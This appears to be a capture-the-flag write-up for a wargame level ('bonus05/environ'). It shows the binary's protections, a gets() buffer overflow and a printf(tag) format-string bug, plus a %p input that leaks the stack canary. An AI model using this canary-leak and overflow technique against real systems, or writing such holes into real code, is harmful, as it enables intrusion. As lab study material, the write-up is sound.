## Infos on the binary

```shell
bonus05@rainfall:~$ checksec environ
[*] '/home/bonus05/environ'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```
Here, we are back with the protections of bonus1-2-3.

There is an unprotected `gets()` in `handle_input`

```c
static void handle_input(void) {
    char buf[88];
    unsigned int i;

    info_leak();

    printf("[ENVIRON] Query: ");
    fflush(stdout);
    gets(buf);
```

To enter that part of code, we need to first use the command `CONNECT:` to have an active connection, and then use the command `SEND:` to send `data` to that connection.

And there is also a `printf(tag)` call, which is a format string vulnerability. We can use it to display the canary address:

```c
static void trace_query(void) {
    char tag[64];

    printf("[ENVIRON] Trace tag: ");
    fflush(stdout);
    if (fgets(tag, 64, stdin) != NULL) {
        printf("[ENVIRON] Resolving ");
        printf(tag);
```

```shell
bonus05@rainfall:~$ ./environ 
  [MATRIX] The environment holds secrets.
  [ENVIRON] Variable vault v1.0
[ENVIRON] Trace tag: %p %p %p %p %p %p %p %p %p %p %p %p %p %p %p %p %p %p %p %p  # x20
[ENVIRON] Resolving 0x7fffffffe050 (nil) (nil) (nil) 0x410 0x7025207025207025 0x2520702520702520 0x2070252070252070 0x7025207025207025 0x2520702520702520 0x2070252070252070 0x7025207025207025 0x20702520702520 (nil) `0x14e393ba641e4400` 0x7fffffffe270 0x5555555558a5 0x7fffffffe350 0x14e393ba641e4400 0x7fffffffe310
```

The canary address is the 15th argument.

The solving of this level is the same as level06.